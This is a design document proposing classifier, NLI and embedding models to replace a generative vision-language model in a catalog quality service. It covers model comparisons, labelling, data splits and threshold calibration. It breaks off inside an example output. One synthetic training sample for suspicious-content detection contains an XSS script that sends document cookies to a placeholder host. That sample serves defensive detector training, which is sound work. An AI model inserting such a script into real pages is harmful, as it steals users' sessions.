# Decision Models for the Catalog Quality Service: Research and Design

**Status:** research and proposal only. Nothing in this document is implemented, and nothing in it changes the Go service, the Rego rules, or the Ollama setup.

**How to read the evidence in this document**

| Marker | Meaning |
|---|---|
| **Measured** | A number produced in this repository by a real run (the file is named) |
| **Model card** | Taken from the model's official card or paper (linked). Re-check the card before use, since cards and licences can change. |
| **Estimate** | An order-of-magnitude figure that must be measured in Phase 1 of the roadmap before any decision |

---

## Contents

1. [Introduction and problem statement](#1-introduction-and-problem-statement)
2. [Existing catalog quality checks](#2-existing-catalog-quality-checks)
3. [Model comparison table](#3-model-comparison-table)
4. [Recommended approach for each check](#4-recommended-approach-for-each-check)
5. [Model details](#5-model-details)
6. [Training and dataset strategy](#6-training-and-dataset-strategy)
7. [Evaluation metrics and thresholds](#7-evaluation-metrics-and-thresholds)
8. [Proposed system architecture](#8-proposed-system-architecture)
9. [Go-to-Python integration](#9-go-to-python-integration)
10. [Hardware and deployment](#10-hardware-and-deployment)
11. [Cost and licensing](#11-cost-and-licensing)
12. [Recommendations and roadmap](#12-recommendations-and-roadmap)

---

## 1. Introduction and problem statement

The service checks catalogs before publication. Today four of its eight checks ask a **generative vision-language model** (Qwen2.5-VL-3B through Ollama, or vLLM) one long question per product. The model writes a JSON answer, and the Rego rules turn that answer into findings.

Measurements in this repository show the limits of that approach:

| Observation | Evidence |
|---|---|
| Slow on the available hardware: 19–46 s per product on the laptop CPU | **Measured**: `eval/codecheck/report.md` (18.9 s avg), `eval/imagematch/results-summary.txt` (46.4 s avg) |
| Needs a GPU to be practical: 5.1 s per product on a Colab T4 | **Measured**: `eval/codecheck/report-vllm-colab.md` |
| Good on some questions, poor on others | **Measured**: image match recall 73% (`eval/imagematch`); code detection recall 77%; legality recall 0% on 20 illegal products (`eval/judge/report.md`) |
| The same model name gives different accuracy under different runtimes | **Measured**: code detection 83.7% (Ollama, 4-bit) vs 73.4% (vLLM, float16) on the same 208 cases |
| No usable confidence: the model's self-reported confidence is not calibrated | Prompt design in `internal/judge/judge.go`. The rules deliberately ignore it. |
| Occasional loops and cut-off answers | **Measured**: 1 of 208 cases on vLLM, several on Ollama |

**The question this document answers:** can smaller, specialised **decision models** be used instead? These are classifiers, similarity models and NLI models that return a score rather than generated text. Are they faster, cheaper, measurable and at least as accurate? If so, which model fits which check, and how would they plug into the existing service?

**The short answer** (details below):

- **Checks 1, 2, 3 and the exact part of 8** are already handled well by deterministic code. They do not need ML.
- **Checks 4, 5, 7 and the near-duplicate part of 8** have strong small-model candidates (SigLIP 2, a lightweight text classifier, a multilingual NLI cross-encoder, multilingual sentence embeddings). These run on a laptop CPU.
- **Check 6 (legality)** cannot be solved by any pretrained model, because legality is a property of **jurisdiction-specific law**, not of the product text. It needs a policy taxonomy maintained by people, a classifier that maps products to that taxonomy, and **human review**.

---

## 2. Existing catalog quality checks

How each check works today, and whether ML is needed at all.

| # | Check | Current implementation | Measured today | ML needed? |
|---|---|---|---|---|
| 1 | Image URL reachability | HTTP fetch with timeout, size limit and private-address block (`internal/media`) | Deterministic | **No.** Reachability is a network fact, not a prediction. |
| 2 | Image blur | Percentile of the absolute Laplacian on a resized greyscale image (`internal/media/inspect.go`). It is designed so a sharp white-on-white product photo is not called blurry. | Not yet measured against labels | **Optional.** Keep the rule. Consider a learned image-quality model only if a labelled blur set shows the rule's error is too high. |
| 3 | Image corruption | Image decoding (`internal/media`) | Deterministic | **No.** "Does it decode?" is exact. |
| 4 | Image–product match | Qwen2.5-VL answers `imageMatchesProduct` | Accuracy 86.7%, recall 73.3%, precision 100%, 46 s per image (150 cases, `eval/imagematch`) | **Yes**: image–text similarity |
| 5 | Suspicious content / code | Symbol rule (`TEXT_EXCESSIVE_SPECIAL_CHARACTERS`) + Qwen `codeCheck` | Symbol rule alone: accuracy 59.7%, recall 44%. Qwen via Ollama: 83.7% / 77%. Qwen via vLLM: 73.4% / 63% (208 cases, `eval/codecheck`) | **Yes**: text classification, plus decoding and rules |
| 6 | Product legality | Word-list rule + Qwen `legalConcern` + age flag rules | Qwen recall 0% on 20 illegal products; 10 legal "tricky" products correctly not flagged (`eval/judge/report.md`) | **Partly.** ML maps product → policy category. The rules and people decide legality. |
| 7 | Spec vs description | Numeric conflict rule + Qwen `contradictions` | Not yet reported for the current prompt | **Yes** for non-numeric conflicts (colour, material, type): NLI |
| 8 | Duplicates | Exact name + description signature and duplicate ids (Rego) | Deterministic | **Optional**: embeddings for *near*-duplicates |

### Existing labelled datasets in this repository

These are the starting benchmark every decision model must be compared on:

| Dataset | Size | Labels | Use |
|---|---|---|---|
| `eval/imagematch/dataset.csv` | 150 | 75 MATCH / 75 MISMATCH, including blurred, dark and look-alike cases | Check 4 test set |
| `eval/judge/cases.json` | 100 | clean, tricky-legal, mismatch, contradiction, illegal | Checks 4, 6, 7 test set |
| `eval/codecheck/cases.json` | 208 | NORMAL / CODE_OR_SCRIPT / OBFUSCATED_CODE / SUSPICIOUS in 12 groups | Check 5 test set |

These sets are **small and partly template-generated**. They are good enough to compare approaches. They are **not** large enough to train on, and they must never be used to train a model that is then tested on them (see [data leakage](#avoiding-data-leakage)).

---

## 3. Model comparison table

Sizes are float32 weights unless noted; memory at runtime is roughly the weight size plus 0.3–1 GB. Licences are from the model cards and must be re-checked before use.

| Model | Kind | Params (approx.) | Weights (approx.) | Input | Output | Useful for | Pretrained use | Fine-tune? | Laptop CPU | Licence |
|---|---|---|---|---|---|---|---|---|---|---|
| [SigLIP 2 base](https://huggingface.co/google/siglip2-base-patch16-224) | Image–text dual encoder | 375 M | 1.5 GB | Image + text | Pairwise similarity → sigmoid score | 4, image near-duplicates (8) | **Yes**, zero-shot | Optional | Yes | Apache-2.0 |
| [SigLIP base](https://huggingface.co/google/siglip-base-patch16-224) | Image–text dual encoder | 203 M | 0.8 GB | Image + English text | Pairwise sigmoid score | 4 | Yes | Optional | Yes | Apache-2.0 |
| [OpenAI CLIP ViT-B/32](https://huggingface.co/openai/clip-vit-base-patch32) | Image–text dual encoder | 151 M | 0.6 GB | Image + English text | Similarity (softmax over candidates) | 4 (research only) | Yes | Optional | Yes | MIT code; the **model card says deployed use is out of scope** |
| [OpenCLIP ViT-B-32 LAION-2B](https://huggingface.co/laion/CLIP-ViT-B-32-laion2B-s34B-b79K) | Image–text dual encoder | 151 M | 0.6 GB | Image + English text | Similarity | 4 | Yes | Optional | Yes | MIT |
| [Multilingual CLIP text encoder](https://huggingface.co/sentence-transformers/clip-ViT-B-32-multilingual-v1) | Text encoder aligned to CLIP image space | 135 M (+ CLIP image encoder) | 0.5 GB + 0.6 GB | Text in 50+ languages; images via CLIP | Embeddings | 4 for Indonesian names | Yes | Optional | Yes | Apache-2.0 |
| [DeBERTa-v3 base](https://huggingface.co/microsoft/deberta-v3-base) | Text encoder (English) | 184 M | 0.7 GB | Text | Hidden states; a head must be trained | 5, 6, 7 **after fine-tuning** | No (no task head) | **Yes** | Yes | MIT |
| [mDeBERTa-v3 base](https://huggingface.co/microsoft/mdeberta-v3-base) | Text encoder (100 languages) | 276 M | 1.1 GB | Text | Hidden states | 5, 6, 7 **after fine-tuning** | No | **Yes** | Yes | MIT |
| [mDeBERTa-v3 NLI (MoritzLaurer)](https://huggingface.co/MoritzLaurer/mDeBERTa-v3-base-xnli-multilingual-nli-2mil7) | NLI cross-encoder (multilingual) | 279 M | 1.1 GB | Premise + hypothesis | entailment / neutral / contradiction probabilities | 7; zero-shot candidate tagging for 6 | **Yes** | Optional | Yes | MIT |
| [DeBERTa-v3 NLI cross-encoder](https://huggingface.co/cross-encoder/nli-deberta-v3-base) | NLI cross-encoder (English) | 184 M | 0.7 GB | Sentence pair | 3 NLI scores | 7 (English only) | Yes | Optional | Yes | Apache-2.0 |
| [IndoBERT base](https://huggingface.co/indobenchmark/indobert-base-p1) | Text encoder (Indonesian) | 124 M | 0.5 GB | Indonesian text | Hidden states | 5, 6 **after fine-tuning** | No | **Yes** | Yes | MIT |
| [XLM-RoBERTa base](https://huggingface.co/FacebookAI/xlm-roberta-base) | Text encoder (100 languages) | 278 M | 1.1 GB | Text | Hidden states | 5, 6 **after fine-tuning** | No | **Yes** | Yes | MIT |
| [CodeBERT](https://huggingface.co/microsoft/codebert-base) | Encoder for code + English | 125 M | 0.5 GB | Code / English text | Hidden states | 5 **after fine-tuning** | No | **Yes** | Yes | MIT (GitHub repo); card has no licence field, so confirm |
| [paraphrase-multilingual-MiniLM-L12-v2](https://huggingface.co/sentence-transformers/paraphrase-multilingual-MiniLM-L12-v2) | Sentence embeddings (50+ languages) | 118 M | 0.5 GB | Text | 384-d vector | 8 near-duplicates; nearest-category lookup for 6 | Yes | Optional | Yes, fast | Apache-2.0 |
| [multilingual-e5-base](https://huggingface.co/intfloat/multilingual-e5-base) | Sentence embeddings (~100 languages) | 278 M | 1.1 GB | Text with `query: ` / `passage: ` prefix | 768-d vector | 8, 6 lookup | Yes | Optional | Yes | MIT |
| [BGE-M3](https://huggingface.co/BAAI/bge-m3) | Embeddings (100+ languages, long input) | 568 M | 2.3 GB | Text up to 8192 tokens | Dense (+ sparse) vectors | 8 for long descriptions | Yes | Optional | Slower | MIT |
| Character n-gram TF-IDF + logistic regression ([scikit-learn](https://scikit-learn.org/stable/modules/feature_extraction.html#text-feature-extraction)) | Classic linear classifier | < 1 M weights | < 50 MB | Text | Class probabilities | 5 | **Trained from scratch** (minutes, CPU) | n/a | Yes, < 1 ms | BSD-3 (library) |
| Perceptual hash ([imagehash](https://github.com/JohannesBuchner/imagehash)) | Non-ML image fingerprint | — | — | Image | 64-bit hash | 8 exact / near-exact image reuse | n/a | n/a | Yes | BSD-2 |
| Qwen2.5-VL-3B (current) | Generative vision-language model | 3.8 B | 3.2 GB (4-bit) / 7.5 GB (fp16) | Image + text | Generated JSON | 4, 5, 6, 7 | Yes | Possible but costly | Slow (19–46 s) | Qwen Research Licence for the 3B ([card](https://huggingface.co/Qwen/Qwen2.5-VL-3B-Instruct)); confirm the commercial terms |

**Models considered and not recommended as the main path**

| Model | Why not |
|---|---|
| [CodeBERTa-language-id](https://huggingface.co/huggingface/CodeBERTa-language-id) | Assumes the input *is* code and names one of 6 languages. It cannot say "this is product text, not code". |
| [all-MiniLM-L6-v2](https://huggingface.co/sentence-transformers/all-MiniLM-L6-v2) | English only; listings are mostly Indonesian |
| Large generative LLMs (7B+) | A specialised classifier is enough for every check except open-ended legality reasoning, which must go to people anyway |

---

## 4. Recommended approach for each check

| # | Check | Recommendation | Model status | Decision logic |
|---|---|---|---|---|
| 1 | URL reachability | **Keep the current rule** | No model | Deterministic |
| 2 | Blur | **Keep the current rule.** Build a labelled blur set. Add a learned image-quality model only if the rule measurably fails. | No model (optional later) | Thresholds tuned on the labelled set |
| 3 | Corruption | **Keep the current rule** | No model | Deterministic |
| 4 | Image–product match | **SigLIP 2 base**, zero-shot first, scoring the image against the product name and against competing category prompts | Pretrained, zero-shot; fine-tune only if validation says so | Calibrated score → PASS / REVIEW / FAIL with two thresholds |
| 5 | Suspicious content | **Layered**: (a) existing symbol rule; (b) decode HTML entities, URL encoding and Base64, then re-check; (c) a char-n-gram logistic-regression classifier; (d) a fine-tuned mDeBERTa-v3 or XLM-R **only if** (c) is not good enough | (c) trained from scratch; (d) fine-tuned | Calibrated probability → two thresholds |
| 6 | Legality | **Policy taxonomy + classifier + human review.** Embedding nearest-category lookup and NLI zero-shot to tag candidates; later a fine-tuned multilingual classifier. **The model never PASSes a sensitive category on its own.** | Pretrained for tagging; fine-tuned later | The category maps to a jurisdiction rule: prohibited → FAIL or REVIEW, restricted → REVIEW unless a permit is verified |
| 7 | Spec vs description | **Keep the numeric rule.** Add the **multilingual mDeBERTa-v3 NLI** cross-encoder for non-numeric attributes (colour, material, type, flavour). | Pretrained; fine-tune on catalog pairs if needed | Maximum contradiction probability over matched pairs → thresholds |
| 8 | Duplicates | **Keep the exact rule.** Add **multilingual-e5-base** (or MiniLM-L12 for speed) text embeddings plus pHash and SigLIP image embeddings for near-duplicates. | Pretrained | Text + image similarity, attribute-aware → REVIEW or FAIL |

**Why this split:** each model is used only for what it was trained to do. SigLIP compares images with text; NLI compares two statements; embeddings measure similarity. Where no pretrained model does the exact job (code in product text, legality under Indonesian law), a model must be **trained on labelled examples**, and the document says so.

---

## 5. Model details

### 5.1 SigLIP and SigLIP 2 (check 4; image near-duplicates in 8)

**What it does.** It encodes an image and a text into the same vector space, so that a matching pair has a high similarity score.

**How it works.**
- It has two encoders: a Vision Transformer (the image is cut into 16×16 patches) and a text transformer.
- CLIP is trained with a *softmax* contrastive loss over the whole batch. SigLIP instead uses a **pairwise sigmoid loss**: every image–text pair is scored independently as "match / no match" ([SigLIP paper](https://arxiv.org/abs/2303.15343)).
- SigLIP 2 adds captioning-based pre-training, self-distillation and masked prediction, and is trained on multilingual data ([SigLIP 2 paper](https://arxiv.org/abs/2502.14786)).

**Why this matters here.**
- A sigmoid score for *one* pair is meaningful on its own. CLIP's softmax score only means something relative to the other candidates.
- Listings are in Indonesian, and SigLIP 2's multilingual training covers that better than English-only CLIP.

| Property | Value |
|---|---|
| Input | RGB image (224×224 for this variant) + text (max 64 tokens) |
| Output | Image embedding, text embedding, pair logit → sigmoid probability |
| Checks | 4 (image vs name); 8 (image–image similarity) |
| Pretrained | Yes. Zero-shot use needs no training. |
| Fine-tuning | Optional, if validation shows systematic errors (for example, look-alike models in one category) |
| Hardware | CPU is fine. A GPU only matters for bulk scoring or fine-tuning. |
| Size | About 375 M parameters, about 1.5 GB fp32 (**model card**) |
| Licence | Apache-2.0 |
| Speed | **Estimate**: tens to a few hundred ms per image on a laptop CPU with ONNX Runtime; text embeddings can be cached |
| Docs | [Transformers SigLIP 2 docs](https://huggingface.co/docs/transformers/model_doc/siglip2) |

**How to use it for check 4.**

1. Absolute similarity varies by category, so do not rely on one global cut-off. Compute three scores:
   - `s_name`: image vs `"a photo of {product name}"`;
   - `s_cat`: image vs `"a photo of {category}"`, from the catalog's category;
   - `s_best_other`: the highest image score against a fixed list of other category prompts (phone, shoe, cake, ...).
2. Mismatch evidence is `s_name` low **and** `s_best_other` clearly above `s_cat`.
3. Fit a small logistic regression on these few features using the validation set. This turns them into a calibrated probability.

**Known limitation.** Dual encoders separate *categories* well (phone vs shoe) but separate *look-alike products in the same category* (two black smartphones of different brands) much less reliably. Qwen also struggled there: 20–50% on look-alikes (**measured**, `eval/judge/report.md`). Look-alike cases should go to **REVIEW**, not be decided automatically, unless a fine-tuned model proves otherwise on held-out data.

### 5.2 CLIP and OpenCLIP (check 4, alternatives)

| Property | Value |
|---|---|
| What / how | The original contrastive image–text model ([paper](https://arxiv.org/abs/2103.00020)). Softmax over candidate texts. |
| Input / output | Image + English text → embeddings, similarity |
| Pretrained | Yes |
| Size | ViT-B/32: 151 M, 0.6 GB |
| Licence | OpenAI weights: MIT, but the **[model card](https://huggingface.co/openai/clip-vit-base-patch32) states that deployed use cases are out of scope**. OpenCLIP LAION weights: MIT. |
| Verdict | Use only as a comparison baseline. Prefer SigLIP 2 (better pairwise scoring, multilingual, clear Apache-2.0 licence). If a CLIP-family model is needed in production, use OpenCLIP weights, paired with the [multilingual text encoder](https://huggingface.co/sentence-transformers/clip-ViT-B-32-multilingual-v1) for Indonesian names. |

### 5.3 DeBERTa-v3 and mDeBERTa-v3 (base encoders for fine-tuning: checks 5, 6, 7)

**What it does.** It turns text into contextual token representations. It is **not** a classifier until a classification head is trained on labelled data.

**How it works.**
- A transformer encoder with **disentangled attention**: content and position are encoded separately.
- It is pre-trained with **replaced-token detection** (ELECTRA-style) ([DeBERTaV3 paper](https://arxiv.org/abs/2111.09543)).
- mDeBERTa-v3 is the same architecture trained on 100 languages, including Indonesian (CC100).

| Property | DeBERTa-v3 base | mDeBERTa-v3 base |
|---|---|---|
| Languages | English | 100, including Indonesian |
| Parameters | 86 M backbone + 98 M embeddings | 86 M backbone + 190 M embeddings |
| Input | Text, up to 512 tokens is typical | Same |
| Output after fine-tuning | Class probabilities | Same |
| Fine-tuning | **Required** for classification | **Required** |
| Hardware | CPU inference is fine; fine-tuning on a GPU (Colab T4 works for base size) | Same |
| Licence | MIT | MIT |

**Verdict.** Use **mDeBERTa-v3** (or XLM-R) as the base if a fine-tuned text classifier is needed for checks 5 or 6, because listings are Indonesian. English-only DeBERTa-v3 fits only if all text is English.

### 5.4 NLI cross-encoders (check 7; candidate tagging for 6)

**What it does.** Given a *premise* and a *hypothesis*, it outputs the probabilities of **entailment, neutral and contradiction**.

**How it works.** Both texts are fed together into one encoder (a cross-encoder), so attention compares them word by word. A 3-way head is trained on NLI datasets.

| Property | Value |
|---|---|
| Recommended | [MoritzLaurer/mDeBERTa-v3-base-xnli-multilingual-nli-2mil7](https://huggingface.co/MoritzLaurer/mDeBERTa-v3-base-xnli-multilingual-nli-2mil7). Multilingual, trained on XNLI and a 2.7 M-pair multilingual NLI set. **Confirm on the card that Indonesian is among its training languages.** |
| English alternative | [cross-encoder/nli-deberta-v3-base](https://huggingface.co/cross-encoder/nli-deberta-v3-base), Apache-2.0 |
| Input | (premise, hypothesis) pair |
| Output | 3 probabilities |
| Pretrained | Yes; usable as is |
| Fine-tuning | Recommended later on catalog-specific pairs |
| Size | 279 M, 1.1 GB |
| Licence | MIT |
| Speed | **Estimate**: tens of ms per pair on CPU. The cost grows with the number of pairs, so pairs must be filtered (see below). |

**How to use it for check 7.**

1. Turn each specification into a sentence: `Warna: Hitam` → "Warna produk ini hitam" ("The product's colour is black").
2. Split the description into sentences. Keep only the sentences that mention the same attribute: match by attribute keywords, or by embedding similarity above a threshold. This keeps the number of pairs small.
3. Run NLI with premise = description sentence and hypothesis = spec sentence.
4. The product score is the **maximum contradiction probability** over the kept pairs, together with the pair that produced it as evidence.

**Known limitations.**
- NLI models are weak on numbers, units and ranges. **Keep the existing numeric rule** for those.
- Mixed-language pairs (an English spec against an Indonesian description) rely on cross-lingual transfer and must be measured.

**For check 6 (candidate tagging only).**
- Zero-shot classification with hypotheses like "Produk ini adalah obat keras" ("This product is a prescription drug") can flag candidate categories.
- It must **not** be the legality decision. See 5.8.

### 5.5 BERT-family classifiers: IndoBERT and XLM-RoBERTa (checks 5, 6 after fine-tuning)

| Property | IndoBERT base p1 | XLM-RoBERTa base |
|---|---|---|
| What | BERT pre-trained on Indonesian (Indo4B) ([paper](https://arxiv.org/abs/2009.05387)) | RoBERTa on 100 languages ([paper](https://arxiv.org/abs/1911.02116)) |
| Size | 124 M, 0.5 GB | 278 M, 1.1 GB |
| Fine-tuning | **Required** | **Required** |
| Licence | MIT | MIT |
| Verdict | Strong for purely Indonesian text; weaker on code and English mixed in | Good all-round multilingual base; handles mixed Indonesian, English and code tokens |

### 5.6 CodeBERT (check 5, evaluated and not recommended as the first choice)

| Property | Value |
|---|---|
| What | A RoBERTa-style encoder pre-trained on code and English text from 6 languages (Python, Java, JavaScript, PHP, Ruby, Go) ([paper](https://arxiv.org/abs/2002.08155)) |
| Input / output | Text or code → hidden states; **no classification head** |
| Fine-tuning | **Required** to become a "code vs product text" classifier |
| Size | 125 M, 0.5 GB |
| Licence | MIT per the [GitHub repo](https://github.com/microsoft/CodeBERT); the HF card has no licence field, so confirm |

**Assessment.**
- CodeBERT knows code well, but it has never seen Indonesian product text, and it does not cover SQL, shell, HTML-entity or Base64 forms specifically.
- The check 5 task is "product text vs anything that is not product text". Character-level patterns carry most of that signal (`<`, `=`, `;`, `()`, `%3C`, long Base64 runs).
- **Recommendation:** start with the char-n-gram linear classifier, which is tiny, fast and explainable. Try a fine-tuned multilingual encoder only if it falls short. Include CodeBERT in that comparison, not as the default.

### 5.7 Sentence embeddings (check 8; category lookup for 6)

**What they do.** They map a whole text to one vector, so semantically similar texts get high cosine similarity ([Sentence-BERT paper](https://arxiv.org/abs/1908.10084)).

| Model | Size | Languages | Licence | Notes |
|---|---|---|---|---|
| [paraphrase-multilingual-MiniLM-L12-v2](https://huggingface.co/sentence-transformers/paraphrase-multilingual-MiniLM-L12-v2) | 118 M | 50+ | Apache-2.0 | Fastest; 128-token limit |
| [multilingual-e5-base](https://huggingface.co/intfloat/multilingual-e5-base) | 278 M | ~100 | MIT | Needs the `passage: ` prefix; 512 tokens ([paper](https://arxiv.org/abs/2402.05672)) |
| [BGE-M3](https://huggingface.co/BAAI/bge-m3) | 568 M | 100+ | MIT | Long inputs up to 8192 tokens; heavier ([paper](https://arxiv.org/abs/2402.03216)) |

**How to use them for check 8.**

1. Embed `name + shortDesc` for every product in the catalog.
2. Find pairs above a similarity threshold. For a catalog of a few thousand items, a brute-force matrix multiply is enough; FAISS is only needed at larger scale.
3. Combine the result with the image evidence: pHash distance for re-used photos, and SigLIP image cosine for the same product photographed differently.
4. **Make it attribute-aware.** Two listings that differ only in size or colour are *variants*, not duplicates. Compare the specifications before flagging.
5. The decision: very high text **and** image similarity with the same attributes → FAIL; high similarity with differences → REVIEW.

### 5.8 Legality (check 6): why no model can decide it alone

- **Legality depends on jurisdiction and on facts outside the listing**: a licence, a registration number, the buyer's age, the seller's permit. The same product can be legal in one market and prohibited in another.
- **The Indonesian context the policy must cover** (the list must be confirmed by legal counsel, and it changes over time):
  - narcotics and psychotropics;
  - drugs, traditional medicines, food and cosmetics requiring BPOM registration;
  - prescription-only medicines;
  - weapons and replicas;
  - protected wildlife;
  - counterfeit goods and trademarks;
  - electronics requiring telecom certification;
  - SNI-mandatory products;
  - halal labelling claims;
  - gambling;
  - forged documents.
- **A pretrained model does not know this list.** Our measurement shows a general VLM missed all 20 illegal products in `eval/judge` (**measured**).

**Recommended design.**

```mermaid
flowchart LR
    P[Product text + category] --> E[Embedding lookup<br/>nearest policy categories]
    P --> N[NLI zero-shot<br/>candidate categories]
    P --> K[Existing word list rule]
    E & N & K --> C["Candidate categories<br/>+ scores"]
    C --> T[("Policy table<br/>per jurisdiction<br/>(maintained by legal)")]
    T --> D{Action}
    D -->|prohibited, high score| F[FAIL]
    D -->|restricted / uncertain| R[REVIEW queue<br/>human decides]
    D -->|no sensitive category| PS[PASS]
```

- The **policy table** is data, not model weights. It maps each category to an action per jurisdiction: prohibited / restricted with permit / allowed. It is versioned and owned by the legal and compliance team.
- **The model only proposes categories.**
  - Phase 1: embeddings plus NLI zero-shot, with no training.
  - Phase 2: a fine-tuned multilingual classifier (mDeBERTa or XLM-R) trained on reviewed decisions.
- **Asymmetric thresholds:** a missed illegal product is far worse than an extra review. Thresholds favour recall and send uncertain cases to REVIEW.
- **Human decisions are logged**, become training labels, and help audit the policy.

### 5.9 Blur (check 2): optional learned quality model

The current rule (Laplacian percentile with a white-background guard) is explainable and fast.

- **Before changing anything:** build a labelled blur set of sharp, light-blur and heavy-blur images in several categories and backgrounds. Measure the rule on it.
- **Only if the rule's error is too high:** evaluate no-reference image-quality models collected in [pyiqa](https://github.com/chaofengc/IQA-PyTorch), such as MUSIQ or CLIP-IQA. Licences differ per model and must be checked individually.
- **A cheaper middle step:** a logistic regression on several classic sharpness features (several Laplacian percentiles, Tenengrad, FFT high-frequency energy), trained on the labelled set.

---

## 6. Training and dataset strategy

### When to use a pretrained model as is, and when to fine-tune

| Situation | Approach |
|---|---|
| The model's training task already equals our task (image–text match, NLI, semantic similarity) | **Pretrained, zero-shot**. Only calibrate thresholds on validation data. |
| The task is close, but errors cluster in one area (look-alike phones, Indonesian spec wording) | **Fine-tune** the pretrained model on catalog examples |
| No pretrained model has this task (product text vs code; mapping to our legality taxonomy) | **Train a head on a pretrained encoder** (fine-tune), or **train a small model from scratch** (char-n-gram logistic regression) |
| A deterministic answer exists (reachability, decoding, exact duplicates) | **No model** |

Nothing in this plan requires training a large network from scratch.

### Collecting data

1. **Real catalog listings** (with permission, and with personal and seller data removed):
   - Published catalogs are mostly **valid** examples.
   - Listings rejected by moderation or reported by users are a source of **invalid** examples.
2. **Hard negatives, generated on purpose**:
   - Image swaps within the same category (look-alikes), not only across categories.
   - Spec edits that change one attribute (colour, material) while the description stays the same.
   - Code payloads from public security corpora, inserted into real descriptions. Check each corpus's licence; for example, PayloadsAllTheThings is MIT.
3. **Legality examples**: built from the policy taxonomy, one set per category, with legal-but-similar counter-examples (kitchen knife vs combat knife, paracetamol vs prescription drugs).
4. **Keep the source of every example** (real, edited or synthetic) in the dataset. Results must be reportable per source.

### Labelling

- **Write a labelling guide per check**, with examples of PASS, FAIL and borderline cases. Borderline examples: a phone case shown on a phone; "black/dark grey".
- **Two independent labellers** for a sample of at least 10%. Measure agreement (Cohen's κ). Low agreement means the guide, not the model, needs fixing.
- **Allow an `UNSURE` label.** Unsure items are excluded from training but kept to test the REVIEW band.
- **Legality labels are made or approved by people trained on the policy**, and record the jurisdiction and the policy version.

### Splitting into train, validation and test

| Split | Share | Used for |
|---|---|---|
| Train | ~70% | Fitting or fine-tuning |
| Validation | ~15% | Model selection, calibration, choosing thresholds |
| Test | ~15% | **One** final measurement. Never used for any choice. |

- Split **by group, not by row**: all listings of the same product, the same seller, the same image, or the same synthetic template go into one split.
- Keep class balance per split (stratified group split).
- For production monitoring, also hold out a **later time period** (time-based test) to measure drift.
- Keep the existing `eval/` datasets as a **separate fixed benchmark**. Never train on them.

### Avoiding data leakage

| Leak | Prevention |
|---|---|
| The same product or image in train and test | Group split by product id, image hash (pHash) and seller |
| Near-duplicate listings across splits | De-duplicate with embeddings before splitting |
| Template-generated cases (like `eval/codecheck`) with the same template on both sides | Split by template id |
| Thresholds tuned on the test set | Tune only on validation |
| Text normalisation or vocabulary fitted on all data (TF-IDF) | Fit on train only; apply to validation and test |
| Labels visible in the input (file names such as `mismatch_03.jpg`, ids) | Strip ids and URLs from model input |

### Sample dataset formats (JSONL, one example per line)

**Check 4: image–product match**
```json
{"id": "im-0001", "group": "prod-8812", "image_path": "images/8812-1.jpg", "name": "Samsung Galaxy A15 128GB Hitam", "category": "smartphone", "label": "MATCH", "source": "real"}
{"id": "im-0002", "group": "prod-8812", "image_path": "images/4410-1.jpg", "name": "Samsung Galaxy A15 128GB Hitam", "category": "smartphone", "label": "MISMATCH", "mismatch_type": "lookalike", "source": "swapped"}
```

**Check 5: suspicious content**
```json
{"id": "sc-0001", "group": "tmpl-xss-03", "field": "shortDesc", "text": "Kopi arabika 250g <script>fetch('//x.example/c?'+document.cookie)</script>", "label": "CODE_OR_SCRIPT", "source": "synthetic"}
{"id": "sc-0002", "group": "prod-1203", "field": "longDesc", "text": "Obeng set 24-in-1 (#0 #1 #2), PH#000, T5-T15", "label": "NORMAL", "source": "real"}
```

**Check 6: legality category**
```json
{"id": "lg-0001", "group": "prod-3310", "text": "Cytotec 200mcg misoprostol 1 strip", "category": "prescription_drug", "jurisdiction": "ID", "policy_version": "2026-11", "action": "PROHIBITED_WITHOUT_LICENCE", "labelled_by": "compliance"}
```

**Check 7: spec–description pairs (NLI)**
```json
{"id": "sd-0001", "group": "prod-5521", "premise": "Mouse wireless warna putih dengan sensor 1600 DPI.", "hypothesis": "Warna produk ini hitam.", "label": "contradiction", "attribute": "colour"}
{"id": "sd-0002", "group": "prod-5521", "premise": "Mouse wireless warna putih dengan sensor 1600 DPI.", "hypothesis": "Warna produk ini putih.", "label": "entailment", "attribute": "colour"}
```

**Check 8: duplicate pairs**
```json
{"id": "dp-0001", "catalog": "cat-77", "a": "item-12", "b": "item-48", "label": "DUPLICATE"}
{"id": "dp-0002", "catalog": "cat-77", "a": "item-12", "b": "item-13", "label": "VARIANT", "note": "same shoe, size 41 vs 42"}
```

**Check 2: blur**
```json
{"id": "bl-0001", "image_path": "images/b-0001.jpg", "label": "SHARP", "background": "white"}
```

---

## 7. Evaluation metrics and thresholds

### Metrics

For each check, take "problem found" (FAIL) as the positive class and count on the **test** set:

| | Predicted FAIL | Predicted PASS |
|---|---|---|
| **Actual problem** | TP (caught) | **FN** (missed problem) |
| **Actual clean** | **FP** (false alarm) | TN |

| Metric | Formula | Question it answers |
|---|---|---|
| Accuracy | (TP + TN) / all | How often is it right overall? Misleading when problems are rare. |
| Precision | TP / (TP + FP) | When it flags, how often is it real? |
| Recall | TP / (TP + FN) | Of real problems, how many are caught? |
| F1 | 2 · P · R / (P + R) | Balance of precision and recall |
| False-positive rate | FP / (FP + TN) | How many honest sellers are wrongly blocked |
| False-negative rate | FN / (FN + TP) | How many problems are published |
| Review rate | REVIEW / all | Human workload created |
| Auto-decision accuracy | Accuracy on non-REVIEW cases only | How good the automatic decisions are |

Also report:
- **Per-group results** (per category, language, source). An overall number can hide one group that fails badly.
- **95% confidence intervals** from bootstrapping. On a 200-case test set, accuracy is only known to within several percentage points, so small differences between models are not real differences.
- **Calibration** (a reliability diagram, expected calibration error), because thresholds depend on it.

### From scores to PASS / FAIL / REVIEW

Each model returns a **score**: the probability that the check fails. Two thresholds turn it into a decision:

```
score ≥ t_fail             → FAIL
score ≤ t_pass             → PASS
t_pass < score < t_fail    → REVIEW
```

**Choosing the thresholds from validation data, not by guessing:**

1. **Calibrate first.** Raw scores (SigLIP logits, softmax outputs) are not probabilities of *our* label. Fit Platt scaling (logistic) or isotonic regression on the validation set, so that a score of 0.9 means "fails about 90% of the time".
2. **Set the business targets per check**, for example:
   - **FAIL** decisions must have precision ≥ 0.98, so an honest seller is rarely blocked automatically.
   - **PASS** decisions must miss ≤ 2% of real problems. For legality, the target is stricter.
3. **Search on validation:**
   - `t_fail` is the lowest threshold where the precision of `score ≥ t` meets the FAIL target.
   - `t_pass` is the highest threshold where the share of problems among `score ≤ t` stays under the PASS target.
4. **Check the review rate.** If REVIEW is too large for the team to handle, the model is not good enough yet: improve it, or accept a looser target consciously.
5. **Confirm once on the test set** and report the confidence interval. Re-tune only on new validation data.

**Example output**

```json
{
  "check_name": "image_product_matching",
  "decision": "REVIEW",
  "confidence": 0.62,
